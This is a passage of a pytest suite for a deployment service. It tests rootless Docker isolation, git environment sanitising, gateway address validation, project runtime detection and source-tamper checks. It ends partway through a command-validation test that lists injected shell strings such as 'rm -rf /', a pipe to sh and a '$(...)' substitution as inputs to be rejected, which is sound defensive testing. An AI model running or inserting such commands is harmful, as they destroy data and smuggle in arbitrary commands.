from __future__ import annotations

import json
import socket
import stat
import subprocess
import tarfile
import zipfile
from pathlib import Path

import pytest
from pydantic import ValidationError

from app.core.config import settings
from app.services.deployment_orchestrator import (
    DeploymentOrchestrationError,
    _compose_document,
    _dockerfile,
    _entrypoint,
    _laravel_deploy_commands,
    _laravel_router,
    _managed_database_environment,
    _runtime_command,
    _validate_effective_compose_policy,
    _validate_private_gateway_host,
    _validate_rust_plan_against_source,
    _verify_secret_files_readable,
    _verify_source_snapshot,
    _write_secret_files,
)
from app.services.deployment_scanner import (
    _composer_php_constraints,
    _lockfile_node_constraints,
    _resolve_node_version,
    _resolve_php_version,
    canonical_plan_hash,
    scan_source,
    validate_command,
    validate_document_root,
)
from app.services.deployment_schemas import (
    DeploymentPlan,
    canonical_deployment_secret_names,
)
from app.services.deployment_runtime import (
    _describe_engine_failure,
    DeploymentRuntimeError,
    RootlessDockerRuntime,
)
from app.services.deployment_source import (
    DeploymentCredential,
    _ensure_safe_source_tree,
    _git_environment,
    DeploymentSourceError,
    clone_repository,
    credential_scope_matches,
    detect_archive_format,
    hash_source_tree,
    ingest_archive,
    validate_credential_scope,
    validate_git_ref,
    validate_git_repository_url,
    validate_known_hosts_scope,
)


def _write_json(path: Path, value: dict) -> None:
    path.write_text(json.dumps(value), encoding="utf-8")


def _write_rust_toolchain(root: Path, version: str) -> None:
    (root / "rust-toolchain.toml").write_text(
        f'[toolchain]\nchannel = "{version}"\n',
        encoding="utf-8",
    )


def _laravel_rust_manifest(
    *,
    package_name: str = "laravel-app",
    rust_version: str = "1.99",
    dependency: str = (
        'laravel-rust = { version = "1.0", features = ["database-postgres"] }'
    ),
) -> str:
    return f"""[package]
name = "{package_name}"
version = "0.1.0"
edition = "2021"
rust-version = "{rust_version}"

[dependencies]
{dependency}
"""


def _valid_laravel_rust_plan() -> dict:
    return {
        "runtime": "laravel-rust",
        "runtime_version": "1.99.0",
        "document_root": "",
        "build_command": "",
        "build_commands": ["cargo build --release"],
        "frontend_build_commands": [
            "npm ci --audit=false --fund=false",
            "npm run build",
        ],
        "deploy_commands": ["/app/bin/laravel-app migrate --force"],
        "start_command": "/app/bin/laravel-app",
        "binary_name": "laravel-app",
        "cargo_features": ["database-postgres"],
        "node_version": "22.18.0",
        "secret_names": ["APP_KEY", "DATABASE_URL", "DB_PASSWORD"],
        "container_port": 3000,
        "health_check_path": "/up",
        "database": {"enabled": True, "engine": "postgresql"},
        "mail": {
            "enabled": False,
            "mode": "local",
            "host": "",
            "port": 25,
            "username": "",
        },
        "enable_tls": False,
        "force_https": False,
        "create_dns_record": False,
        "environment": {},
    }


def test_rootless_runtime_rejects_rootful_socket(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(
        settings,
        "DEPLOYMENT_DOCKER_HOST",
        "unix:///var/run/docker.sock",
    )

    with pytest.raises(DeploymentRuntimeError, match="rootful"):
        RootlessDockerRuntime()


def test_rootless_runtime_rejects_symlink_to_rootful_socket(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    socket_link = tmp_path / "docker.sock"
    socket_link.symlink_to("/var/run/docker.sock")
    monkeypatch.setattr(
        settings,
        "DEPLOYMENT_DOCKER_HOST",
        f"unix://{socket_link}",
    )

    with pytest.raises(DeploymentRuntimeError, match="rootful"):
        RootlessDockerRuntime()


@pytest.mark.asyncio
async def test_docker_commands_use_an_isolated_cli_configuration(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setenv("DOCKER_CONFIG", "/sensitive/default-docker-config")
    monkeypatch.setenv("DOCKER_CONTEXT", "production")
    monkeypatch.setenv("DOCKER_TLS_VERIFY", "1")
    monkeypatch.setenv("DOCKER_CERT_PATH", "/sensitive/docker-certs")
    runtime = object.__new__(RootlessDockerRuntime)
    runtime._host = "unix:///tmp/nexopanel-rootless.sock"

    result = await runtime._execute(
        ["/usr/bin/env"],
        cwd=None,
        env=None,
        timeout=10,
        on_output=None,
    )

    assert result.ok, result.stderr
    environment = dict(
        line.split("=", 1)
        for line in result.stdout.splitlines()
        if "=" in line
    )
    assert environment["DOCKER_HOST"] == runtime._host
    assert environment["DOCKER_CONFIG"] != "/sensitive/default-docker-config"
    assert environment["BUILDX_CONFIG"].startswith(environment["DOCKER_CONFIG"])
    assert "DOCKER_CONTEXT" not in environment
    assert "DOCKER_TLS_VERIFY" not in environment
    assert "DOCKER_CERT_PATH" not in environment
    assert not Path(environment["DOCKER_CONFIG"]).exists()


def test_git_environment_drops_proxy_and_ssh_agent_bypass(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setenv("HTTPS_PROXY", "http://proxy.internal:8080")
    monkeypatch.setenv("ALL_PROXY", "socks5://proxy.internal:1080")
    monkeypatch.setenv("SSH_AUTH_SOCK", "/tmp/agent.sock")

    environment = _git_environment()

    assert "HTTPS_PROXY" not in environment
    assert "ALL_PROXY" not in environment
    assert "SSH_AUTH_SOCK" not in environment


def test_database_and_mail_gateways_reject_public_or_ambiguous_addresses() -> None:
    _validate_private_gateway_host("host.docker.internal", "managed database")
    _validate_private_gateway_host("10.20.30.40", "managed database")

    for invalid in ("8.8.8.8", "0.0.0.0", "::", "127.0.0.1", "224.0.0.1"):
        with pytest.raises(DeploymentOrchestrationError):
            _validate_private_gateway_host(invalid, "managed database")


@pytest.mark.asyncio
async def test_schema_bootstrap_upgrades_a_legacy_deployment_table(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Existing installations must gain the new deployment columns."""
    from sqlalchemy import text

    from app.db import bootstrap
    from app.db.session import create_engine_and_session

    database_path = tmp_path / "legacy.sqlite"
    legacy_engine, _ = create_engine_and_session(
        f"sqlite+aiosqlite:///{database_path}"
    )
    async with legacy_engine.begin() as conn:
        await conn.execute(
            text(
                "CREATE TABLE deployments ("
                "id INTEGER PRIMARY KEY AUTOINCREMENT, "
                "name VARCHAR(128) NOT NULL, "
                "domain VARCHAR(255) NOT NULL"
                ")"
            )
        )
        await conn.execute(
            text("INSERT INTO deployments (name, domain) VALUES ('legacy', 'legacy.example.com')")
        )

    monkeypatch.setattr(bootstrap, "engine", legacy_engine)
    try:
        await bootstrap.init_db_schema()
        async with legacy_engine.connect() as conn:
            result = await conn.execute(text("PRAGMA table_info(deployments)"))
            columns = {str(row[1]) for row in result.fetchall()}
            indexes = await conn.execute(text("PRAGMA index_list(deployments)"))
            index_names = {str(row[1]) for row in indexes.fetchall()}
    finally:
        await legacy_engine.dispose()

    assert {
        "previous_vhost",
        "source_revision",
        "active_job_id",
        "original_vhost",
        "original_vhost_enabled",
        "vhost_managed",
        "cleanup_pending",
        "cleanup_started_at",
        "binding_type",
        "bind_port",
    } <= columns
    # The route of a deployment is the host together with the port, so the
    # unique index of the host alone is replaced.
    assert "ux_deployments_route" in index_names
    assert "ux_deployments_domain" not in index_names


def test_scan_source_detects_node_application(tmp_path: Path) -> None:
    _write_json(
        tmp_path / "package.json",
        {
            "name": "example",
            "scripts": {"build": "vite build", "start": "node server.js"},
            "engines": {"node": ">=20.11"},
            "dependencies": {"express": "^4.0.0", "pg": "^8.0.0"},
        },
    )
    (tmp_path / "package-lock.json").write_text("{}", encoding="utf-8")

    result = scan_source(tmp_path)
    plan = result["plan"]

    assert plan["runtime"] == "nodejs"
    assert plan["runtime_version"] == "20.20.2"
    assert plan["build_command"] == "npm run build"
    assert plan["start_command"] == "npm run start"
    assert plan["container_port"] == 3000
    assert plan["database"] == {"enabled": True, "engine": "postgresql"}
    assert plan["mail"]["mode"] == "local"
    assert result["detection"]["confidence"] >= 0.8
    assert result["detection"]["evidence"]["lockfile"] == "package-lock.json"


def test_scan_source_detects_python_frameworks(tmp_path: Path) -> None:
    (tmp_path / "requirements.txt").write_text(
        "fastapi==0.115.0\nuvicorn>=0.30\npsycopg[binary]==3.2\n",
        encoding="utf-8",
    )
    (tmp_path / "pyproject.toml").write_text(
        '[project]\nname = "api"\nrequires-python = ">=3.12"\n', encoding="utf-8"
    )

    result = scan_source(tmp_path)
    plan = result["plan"]

    assert plan["runtime"] == "python"
    assert plan["runtime_version"] == "3.12.0"
    assert plan["start_command"].startswith("uvicorn ")
    assert plan["build_command"] == "pip install -r requirements.txt"
    assert plan["database"]["engine"] == "postgresql"


def test_scan_source_detects_php_application(tmp_path: Path) -> None:
    _write_json(
        tmp_path / "composer.json",
        {
            "require": {"php": "^8.2", "monolog/monolog": "^3.0"},
            "config": {"platform": {"php": "8.2.5"}},
        },
    )
    (tmp_path / "composer.lock").write_text("{}", encoding="utf-8")
    (tmp_path / "public").mkdir()
    (tmp_path / "public" / "index.php").write_text("<?php", encoding="utf-8")

    result = scan_source(tmp_path)
    plan = result["plan"]

    assert plan["runtime"] == "php"
    assert plan["runtime_version"] == "8.2.5"
    assert plan["document_root"] == "public"
    assert plan["build_command"].startswith("composer install")
    assert plan["start_command"] == "php -S 0.0.0.0:8000 -t public"


def test_scan_source_detects_laravel_application_with_frontend(tmp_path: Path) -> None:
    _write_json(
        tmp_path / "composer.json",
        {
            "require": {"php": "^8.3", "laravel/framework": "^13.17"},
        },
    )
    _write_json(
        tmp_path / "composer.lock",
        {
            "packages": [
                {"name": "symfony/console", "require": {"php": ">=8.4.1"}},
                {"name": "laravel/framework", "require": {"php": "^8.2|^8.3|^8.4"}},
            ],
        },
    )
    (tmp_path / "public").mkdir()
    (tmp_path / "public" / "index.php").write_text("<?php", encoding="utf-8")
    _write_json(
        tmp_path / "package.json",
        {"scripts": {"build": "vite build"}},
    )
    _write_json(
        tmp_path / "package-lock.json",
        {
            "packages": {
                "": {},
                "node_modules/vite": {"version": "8.4.0", "engines": {"node": "^20.19.0 || >=22.12.0"}},
                "node_modules/undici": {"version": "8.14.0", "engines": {"node": ">=22.19.0"}},
            }
        },
    )

    result = scan_source(tmp_path)
    plan = result["plan"]

    # The application is a Laravel application, not a Node.js application. The
    # package manifest beside it builds the frontend assets of the framework.
    assert plan["runtime"] == "laravel"
    # The locked dependencies need a newer PHP than the manifest declares.
    assert plan["runtime_version"] == "8.4.28"
    assert plan["document_root"] == "public"
    assert plan["build_command"].startswith("composer install")
    assert plan["frontend_build_commands"] == [
        "npm ci --audit=false --fund=false",
        "npm run build",
    ]
    # The locked dependencies need a newer Node.js than the manifest declares.
    assert plan["node_version"] == "22.23.5"
    assert plan["start_command"] == (
        "php -S 0.0.0.0:8000 -t public /app/nexopanel-router.php"
    )
    assert plan["container_port"] == 8000
    assert plan["secret_names"] == ["APP_KEY"]
    assert plan["environment"]["LOG_CHANNEL"] == "stderr"
    assert result["detection"]["confidence"] >= 0.9
    assert result["detection"]["warnings"] == []
    assert result["detection"]["evidence"]["laravel_framework"] == "^13.17"


def test_scan_source_keeps_the_pinned_node_release(tmp_path: Path) -> None:
    _write_json(
        tmp_path / "package.json",
        {
            "scripts": {"build": "vite build", "start": "node server.js"},
            "engines": {"node": "22.12.0"},
        },
    )

    result = scan_source(tmp_path)

    assert result["plan"]["runtime_version"] == "22.12.0"


def test_the_node_resolver_picks_the_lowest_accepted_approved_release() -> None:
    # The alternatives of a range are joined with "||", so the range accepts
    # every version from its lowest bound upwards.  The requirements of the
    # dependencies are joined with "AND", so the highest bound decides.
    assert _resolve_node_version(
        ["^20.19.0 || >=22.12.0", ">=22.19.0", "^20.19.0 || ^22.12.0 || >=23"]
    ) == "22.23.5"
    assert _resolve_node_version([">= 18"]) == "18.20.8"
    assert _resolve_node_version([">= 20", "< 21"]) == "20.20.2"
    assert _resolve_node_version(["^22.12.0"]) == "22.23.5"
    assert _resolve_node_version([]) == "24.23.0"
    assert _resolve_node_version(["*"]) == "24.23.0"


def test_the_node_resolver_keeps_an_exact_pin() -> None:
    # A project that pins a release exactly keeps it - there is no approved
    # patch release of that line.
    assert _resolve_node_version(["22.12.0"]) == "22.12.0"


def test_the_php_resolver_picks_the_lowest_accepted_approved_release() -> None:
    assert _resolve_php_version(["^8.3", ">=8.4.1"]) == "8.4.28"
    assert _resolve_php_version(["^8.2"]) == "8.2.29"
    assert _resolve_php_version(["^8.1"]) == "8.1.33"
    assert _resolve_php_version(["8.2 - 8.6"]) == "8.2.29"
    assert _resolve_php_version(["~8.4.0 || ~8.5.0 || ~8.6.0"]) == "8.4.28"
    assert _resolve_php_version([]) == "8.2.29"
    # A release that is newer than every approved line has no image.
    assert _resolve_php_version([">=8.5"]) is None


def test_the_lockfile_declares_the_node_version_of_the_dependencies(
    tmp_path: Path,
) -> None:
    _write_json(
        tmp_path / "package-lock.json",
        {
            "packages": {
                "": {"engines": {"node": ">=20"}},
                "node_modules/vite": {
                    "engines": {"node": "^20.19.0 || >=22.12.0"}
                },
                "node_modules/undici": {"engines": {"node": ">=22.19.0"}},
                "node_modules/no-engines": {},
            }
        },
    )

    constraints = _lockfile_node_constraints(tmp_path)

    assert ">=20" in constraints
    assert "^20.19.0 || >=22.12.0" in constraints
    assert ">=22.19.0" in constraints
    assert _resolve_node_version(constraints) == "22.23.5"


def test_the_composer_lockfile_declares_the_php_version_of_the_dependencies(
    tmp_path: Path,
) -> None:
    _write_json(
        tmp_path / "composer.lock",
        {
            "packages": [
                {"name": "symfony/console", "require": {"php": ">=8.4.1"}},
                {"name": "laravel/framework", "require": {"php": "^8.2|^8.3|^8.4"}},
            ],
            "packages-dev": [
                {"name": "phpunit/phpunit", "require": {"php": ">=8.3"}},
            ],
        },
    )

    constraints = _composer_php_constraints(tmp_path, {"composer.lock": [tmp_path / "composer.lock"]})

    assert ">=8.4.1" in constraints
    assert "^8.2|^8.3|^8.4" in constraints
    assert ">=8.3" in constraints
    assert _resolve_php_version(constraints) == "8.4.28"


def test_scan_source_ignores_a_requirements_file_of_a_subdirectory(
    tmp_path: Path,
) -> None:
    helper = tmp_path / "tools"
    helper.mkdir()
    (helper / "requirements.txt").write_text("requests==2.32.0\n", encoding="utf-8")
    _write_json(
        tmp_path / "package.json",
        {
            "scripts": {"build": "vite build", "start": "node server.js"},
        },
    )

    result = scan_source(tmp_path)

    assert result["plan"]["runtime"] == "nodejs"


def test_scan_source_detects_generic_rust_with_frontend(tmp_path: Path) -> None:
    (tmp_path / "Cargo.toml").write_text(
        """[package]
name = "worker"
version = "0.1.0"
edition = "2021"
rust-version = "1.85"
default-run = "worker"
""",
        encoding="utf-8",
    )
    (tmp_path / "Cargo.lock").write_text("# lockfile\n", encoding="utf-8")
    _write_rust_toolchain(tmp_path, "1.85.0")
    _write_json(
        tmp_path / "package.json",
        {
            "scripts": {"build": "vite build"},
            "engines": {"node": ">=22.18"},
        },
    )
    (tmp_path / "package-lock.json").write_text("{}", encoding="utf-8")

    result = scan_source(tmp_path)
    plan = result["plan"]

    assert plan["runtime"] == "rust"
    assert plan["runtime_version"] == "1.85.0"
    assert plan["binary_name"] == "worker"
    assert plan["build_command"] == ""
    assert plan["build_commands"] == ["cargo build --release"]
    assert plan["frontend_build_commands"] == [
        "npm ci --audit=false --fund=false",
        "npm run build",
    ]
    assert plan["start_command"] == "/app/bin/worker"
    assert plan["health_check_path"] == "/"
    assert plan["database"] == {"enabled": False, "engine": "mariadb"}
    assert plan["secret_names"] == []
    assert plan["node_version"] == "22.23.5"
    assert result["detection"]["evidence"]["cargo_lock"] is True
    assert result["detection"]["evidence"]["frontend_build_script"] is True
    assert not any(
        "multiple runtimes" in warning for warning in result["detection"]["warnings"]
    )


@pytest.mark.parametrize(
    ("manifest", "files", "expected"),
    [
        (
            """[package]
name = "package-name"
version = "0.1.0"
edition = "2021"
default-run = "preferred"
""",
            {"src/main.rs": "fn main() {}"},
            "preferred",
        ),
        (
            """[package]
name = "package-name"
version = "0.1.0"
edition = "2021"
""",
            {"src/main.rs": "fn main() {}"},
            "package-name",
        ),
        (
            """[package]
name = "package-name"
version = "0.1.0"
edition = "2021"

[[bin]]
name = "only-tool"
path = "src/tool.rs"
""",
            {"src/tool.rs": "fn main() {}"},
            "only-tool",
        ),
    ],
)
def test_generic_rust_binary_selection_follows_cargo_semantics(
    tmp_path: Path,
    manifest: str,
    files: dict[str, str],
    expected: str,
) -> None:
    (tmp_path / "Cargo.toml").write_text(manifest, encoding="utf-8")
    for relative, content in files.items():
        target = tmp_path / relative
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content, encoding="utf-8")

    plan = scan_source(tmp_path)["plan"]

    assert plan["runtime"] == "rust"
    assert plan["binary_name"] == expected
    assert plan["start_command"] == f"/app/bin/{expected}"


def test_generic_rust_requires_an_unambiguous_binary(tmp_path: Path) -> None:
    (tmp_path / "Cargo.toml").write_text(
        """[package]
name = "package-name"
version = "0.1.0"
edition = "2021"

[[bin]]
name = "first"
path = "src/first.rs"

[[bin]]
name = "second"
path = "src/second.rs"
""",
        encoding="utf-8",
    )

    with pytest.raises(ValueError, match="does not identify one runnable binary"):
        scan_source(tmp_path)


def test_source_walk_never_follows_directory_symlinks(tmp_path: Path) -> None:
    """A self-referencing link must not make the traversal loop forever."""
    root = tmp_path / "source"
    root.mkdir()
    (root / "app.txt").write_text("content", encoding="utf-8")
    (root / "loop").symlink_to(root, target_is_directory=True)

    with pytest.raises(DeploymentSourceError, match="symbolic link"):
        _ensure_safe_source_tree(root)

    with pytest.raises(DeploymentSourceError, match="unsupported link"):
        hash_source_tree(root)

    # The scanner must also terminate instead of walking the cycle.
    with pytest.raises(ValueError, match="could not detect"):
        scan_source(root)


def test_source_snapshot_verification_rejects_post_review_tampering(
    tmp_path: Path,
) -> None:
    source = tmp_path / "source"
    source.mkdir()
    (source / "app.txt").write_text("original", encoding="utf-8")
    digest = hash_source_tree(source)

    _verify_source_snapshot(source, digest)

    (source / "app.txt").write_text("tampered", encoding="utf-8")
    with pytest.raises(DeploymentOrchestrationError, match="changed after review"):
        _verify_source_snapshot(source, digest)


def test_rust_plan_is_revalidated_against_the_reviewed_source(tmp_path: Path) -> None:
    (tmp_path / "Cargo.toml").write_text(
        """[package]
name = "demo-app"
version = "0.1.0"
edition = "2021"
""",
        encoding="utf-8",
    )
    (tmp_path / "src").mkdir()
    (tmp_path / "src" / "main.rs").write_text("fn main() {}\n", encoding="utf-8")
    plan = DeploymentPlan.model_validate(scan_source(tmp_path)["plan"])

    _validate_rust_plan_against_source(plan, tmp_path)

    with pytest.raises(DeploymentOrchestrationError, match="binary name"):
        _validate_rust_plan_against_source(
            plan.model_copy(update={"binary_name": "other-binary"}),
            tmp_path,
        )

    with pytest.raises(DeploymentOrchestrationError, match="toolchain"):
        _validate_rust_plan_against_source(
            plan.model_copy(update={"runtime_version": "1.80.0"}),
            tmp_path,
        )


def test_laravel_rust_effective_features_include_default_project_graph(
    tmp_path: Path,
) -> None:
    (tmp_path / "Cargo.toml").write_text(
        """[package]
name = "laravel-app"
version = "0.1.0"
edition = "2021"
rust-version = "1.99"

[dependencies]
laravel-rust = { version = "1.0", optional = true, features = ["database-postgres", "redis"] }

[features]
default = ["database", "observability"]
database = ["dep:laravel-rust"]
observability = []
""",
        encoding="utf-8",
    )
    _write_rust_toolchain(tmp_path, "1.99.0")

    plan = scan_source(tmp_path)["plan"]

    assert plan["cargo_features"] == [
        "database",
        "database-postgres",
        "observability",
        "redis",
    ]
    assert plan["database"] == {"enabled": True, "engine": "postgresql"}


def test_laravel_rust_effective_features_handle_weak_dependency_features(
    tmp_path: Path,
) -> None:
    (tmp_path / "Cargo.toml").write_text(
        """[package]
name = "laravel-app"
version = "0.1.0"
edition = "2021"
rust-version = "1.99"

[dependencies]
laravel-rust = { version = "1.0", optional = true, features = ["database-postgres"] }

[features]
default = ["activate", "weak"]
activate = ["dep:laravel-rust"]
weak = ["laravel-rust?/redis"]
""",
        encoding="utf-8",
    )

    plan = scan_source(tmp_path)["plan"]

    assert plan["cargo_features"] == [
        "activate",
        "database-postgres",
        "redis",
        "weak",
    ]


def test_laravel_rust_weak_feature_does_not_activate_optional_dependency(
    tmp_path: Path,
) -> None:
    (tmp_path / "Cargo.toml").write_text(
        """[package]
name = "laravel-app"
version = "0.1.0"
edition = "2021"
rust-version = "1.99"

[dependencies]
laravel-rust = { version = "1.0", optional = true }

[features]
default = ["weak"]
weak = ["laravel-rust?/redis"]
""",
        encoding="utf-8",
    )
    (tmp_path / "src").mkdir()
    (tmp_path / "src" / "main.rs").write_text("fn main() {}\n", encoding="utf-8")

    plan = scan_source(tmp_path)["plan"]

    # The optional dependency is not part of the default build, so the
    # project is a generic Rust application rather than a Laravel Rust one.
    assert plan["runtime"] == "rust"
    assert plan["cargo_features"] == []
    assert plan["health_check_path"] == "/"
    assert plan["database"] == {"enabled": False, "engine": "mariadb"}


def test_laravel_rust_dependency_can_be_inherited_from_the_workspace(
    tmp_path: Path,
) -> None:
    (tmp_path / "Cargo.toml").write_text(
        """[package]
name = "laravel-app"
version = "0.1.0"
edition = "2021"
rust-version = "1.99"

[dependencies]
laravel-rust = { workspace = true }

[workspace.dependencies]
laravel-rust = { version = "1.0", features = ["database-postgres"] }
""",
        encoding="utf-8",
    )
    _write_rust_toolchain(tmp_path, "1.99.0")

    plan = scan_source(tmp_path)["plan"]

    assert plan["runtime"] == "laravel-rust"
    assert plan["cargo_features"] == ["database-postgres"]
    assert plan["database"] == {"enabled": True, "engine": "postgresql"}


def test_laravel_rust_dependency_can_be_declared_for_a_target(
    tmp_path: Path,
) -> None:
    (tmp_path / "Cargo.toml").write_text(
        """[package]
name = "laravel-app"
version = "0.1.0"
edition = "2021"
rust-version = "1.99"

[target.'cfg(unix)'.dependencies]
laravel-rust = { version = "1.0", features = ["database-mysql"] }
""",
        encoding="utf-8",
    )
    _write_rust_toolchain(tmp_path, "1.99.0")

    plan = scan_source(tmp_path)["plan"]

    assert plan["runtime"] == "laravel-rust"
    assert plan["cargo_features"] == ["database-mysql"]
    assert plan["database"] == {"enabled": True, "engine": "mariadb"}


def test_workspace_only_laravel_rust_dependency_is_not_a_laravel_rust_app(
    tmp_path: Path,
) -> None:
    (tmp_path / "Cargo.toml").write_text(
        """[package]
name = "plain-app"
version = "0.1.0"
edition = "2021"

[dependencies]

[workspace.dependencies]
laravel-rust = { version = "1.0", features = ["database-postgres"] }
""",
        encoding="utf-8",
    )
    (tmp_path / "src").mkdir()
    (tmp_path / "src" / "main.rs").write_text("fn main() {}\n", encoding="utf-8")

    plan = scan_source(tmp_path)["plan"]

    assert plan["runtime"] == "rust"
    assert plan["cargo_features"] == []


def test_scan_source_detects_laravel_rust_output(tmp_path: Path) -> None:
    (tmp_path / "Cargo.toml").write_text(
        _laravel_rust_manifest(),
        encoding="utf-8",
    )
    (tmp_path / "Cargo.lock").write_text("# lockfile\n", encoding="utf-8")
    _write_rust_toolchain(tmp_path, "1.99.0")

    result = scan_source(tmp_path)
    plan = result["plan"]

    assert plan["runtime"] == "laravel-rust"
    assert plan["runtime_version"] == "1.99.0"
    assert plan["binary_name"] == "laravel-app"
    assert plan["build_commands"] == ["cargo build --release"]
    assert plan["deploy_commands"] == ["/app/bin/laravel-app migrate --force"]
    assert plan["start_command"] == "/app/bin/laravel-app"
    assert plan["health_check_path"] == "/up"
    assert plan["cargo_features"] == ["database-postgres"]
    assert plan["database"] == {"enabled": True, "engine": "postgresql"}
    assert plan["secret_names"] == ["APP_KEY", "DATABASE_URL", "DB_PASSWORD"]
    assert result["detection"]["evidence"]["laravel_rust_dependency"] is True


def test_scan_source_reports_the_laravel_options(tmp_path: Path) -> None:
    (tmp_path / "Cargo.toml").write_text(
        _laravel_rust_manifest(),
        encoding="utf-8",
    )
    (tmp_path / "Cargo.lock").write_text("# lockfile\n", encoding="utf-8")
    _write_rust_toolchain(tmp_path, "1.99.0")

    plan = scan_source(tmp_path)["plan"]

    # The release has a database, so the migrations of the framework run.
    assert plan["laravel"]["run_migrations"] is True
    assert plan["laravel"]["optimize"] is True
    assert plan["laravel"]["storage_link"] is True
    assert plan["laravel"]["log_level"] == "info"
    # Without an environment template the drivers follow the release: the
    # database of the release holds the cache, the sessions and the jobs.
    assert plan["laravel"]["cache_store"] == "database"
    assert plan["laravel"]["session_driver"] == "database"
    assert plan["laravel"]["queue_connection"] == "database"


def test_scan_source_reads_the_laravel_drivers_of_the_environment(tmp_path: Path) -> None:
    (tmp_path / "Cargo.toml").write_text(
        _laravel_rust_manifest(),
        encoding="utf-8",
    )
    (tmp_path / "Cargo.lock").write_text("# lockfile\n", encoding="utf-8")
    (tmp_path / ".env.example").write_text(
        "\n".join(
            [
                "APP_ENV=local",
                "# The drivers of the application.",
                "CACHE_STORE=database",
                "SESSION_DRIVER=database",
                'QUEUE_CONNECTION="sync"',
                "",
            ]
        ),
        encoding="utf-8",
    )
    _write_rust_toolchain(tmp_path, "1.99.0")

    result = scan_source(tmp_path)
    plan = result["plan"]

    assert plan["laravel"]["cache_store"] == "database"
    assert plan["laravel"]["session_driver"] == "database"
    assert plan["laravel"]["queue_connection"] == "sync"
    assert result["detection"]["evidence"]["laravel_env_file"] == ".env.example"
    assert ".env.example" in result["detection"]["detected_files"]


def test_scan_source_ignores_a_driver_the_framework_does_not_know(
    tmp_path: Path,
) -> None:
    (tmp_path / "Cargo.toml").write_text(
        _laravel_rust_manifest(),
        encoding="utf-8",
    )
    (tmp_path / ".env.example").write_text(
        "CACHE_STORE=file\nSESSION_DRIVER=array\nQUEUE_CONNECTION=beanstalkd\n",
        encoding="utf-8",
    )
    _write_rust_toolchain(tmp_path, "1.99.0")

    plan = scan_source(tmp_path)["plan"]

    assert plan["laravel"]["cache_store"] == "database"
    assert plan["laravel"]["session_driver"] == "database"
    assert plan["laravel"]["queue_connection"] == "database"


def test_the_laravel_drivers_of_a_release_without_a_database(tmp_path: Path) -> None:
    (tmp_path / "Cargo.toml").write_text(
        _laravel_rust_manifest(
            dependency='laravel-rust = { version = "1.0", features = [] }'
        ),
        encoding="utf-8",
    )
    _write_rust_toolchain(tmp_path, "1.99.0")

    plan = scan_source(tmp_path)["plan"]

    assert plan["database"] == {"enabled": False, "engine": "mariadb"}
    assert plan["laravel"]["cache_store"] == "memory"
    assert plan["laravel"]["session_driver"] == "cookie"
    assert plan["laravel"]["queue_connection"] == "sync"


def test_the_laravel_options_are_neutral_for_the_other_runtimes(tmp_path: Path) -> None:
    (tmp_path / "package.json").write_text(
        json.dumps({"name": "demo", "scripts": {"start": "node server.js"}}),
        encoding="utf-8",
    )

    plan = scan_source(tmp_path)["plan"]

    assert plan["runtime"] == "nodejs"
    assert plan["laravel"]["run_migrations"] is False


def test_scan_source_detects_renamed_laravel_rust_dependency(tmp_path: Path) -> None:
    (tmp_path / "Cargo.toml").write_text(
        _laravel_rust_manifest(
            dependency=(
                'laravel = { package = "laravel-rust", version = "1.0", '
                'features = ["database-mysql"] }'
            )
        ),
        encoding="utf-8",
    )
    _write_rust_toolchain(tmp_path, "1.99.0")

    plan = scan_source(tmp_path)["plan"]

    assert plan["runtime"] == "laravel-rust"
    assert plan["cargo_features"] == ["database-mysql"]
    assert plan["database"] == {"enabled": True, "engine": "mariadb"}
    assert plan["deploy_commands"] == ["/app/bin/laravel-app migrate --force"]


def test_laravel_rust_requires_rust_199_or_newer(tmp_path: Path) -> None:
    (tmp_path / "Cargo.toml").write_text(
        _laravel_rust_manifest(rust_version="1.98.0"),
        encoding="utf-8",
    )

    with pytest.raises(ValueError, match="1\\.99"):
        scan_source(tmp_path)


def test_laravel_rust_rejects_toolchain_older_than_199(tmp_path: Path) -> None:
    (tmp_path / "Cargo.toml").write_text(
        _laravel_rust_manifest(rust_version=""),
        encoding="utf-8",
    )
    _write_rust_toolchain(tmp_path, "1.98.0")

    with pytest.raises(ValueError, match="1\\.99"):
        scan_source(tmp_path)


def test_rust_toolchain_plain_file_is_honored(tmp_path: Path) -> None:
    (tmp_path / "Cargo.toml").write_text(
        _laravel_rust_manifest(),
        encoding="utf-8",
    )
    (tmp_path / "rust-toolchain").write_text("1.99.0\n", encoding="utf-8")

    plan = scan_source(tmp_path)["plan"]

    assert plan["runtime_version"] == "1.99.0"


def test_generic_rust_uses_numeric_toolchain_and_package_minimum(tmp_path: Path) -> None:
    (tmp_path / "Cargo.toml").write_text(
        """[package]
name = "worker"
version = "0.1.0"
edition = "2021"
rust-version = "1.99"
default-run = "worker"
""",
        encoding="utf-8",
    )
    _write_rust_toolchain(tmp_path, "1.98.0")

    with pytest.raises(ValueError, match="older than the package"):
        scan_source(tmp_path)


def test_laravel_rust_plan_requires_matching_database_feature() -> None:
    mismatched = _valid_laravel_rust_plan()
    mismatched["database"] = {"enabled": True, "engine": "mariadb"}

    with pytest.raises(ValidationError, match="database-mysql"):
        DeploymentPlan.model_validate(mismatched)

    missing = _valid_laravel_rust_plan()
    missing["cargo_features"] = []
    with pytest.raises(ValidationError, match="database-postgres"):
        DeploymentPlan.model_validate(missing)


def test_plan_round_trip_preserves_secret_names() -> None:
    plan = _valid_laravel_rust_plan()

    round_tripped = DeploymentPlan.model_validate(plan).model_dump(mode="json")

    assert round_tripped["secret_names"] == [
        "APP_KEY",
        "DATABASE_URL",
        "DB_PASSWORD",
    ]


def test_canonical_secret_names_include_app_key_and_database_url() -> None:
    assert canonical_deployment_secret_names(
        runtime="laravel-rust",
        database_enabled=True,
        environment={},
    ) == ["APP_KEY", "DATABASE_URL", "DB_PASSWORD"]
    assert canonical_deployment_secret_names(
        runtime="laravel-rust",
        database_enabled=False,
        environment={},
    ) == ["APP_KEY"]
    assert canonical_deployment_secret_names(
        runtime="rust",
        database_enabled=True,
        environment={},
    ) == ["DATABASE_URL", "DB_PASSWORD"]


def test_command_document_root_and_hash_validation() -> None:
    assert validate_command("npm run build") == "npm run build"
    assert validate_document_root("public/./assets") == "public/assets"
    for command in (
        "npm run build && rm -rf /",
        "npm run build; rm -rf /",
        "npm run build | sh",
        "$(touch /tmp/nexopanel-injected)",
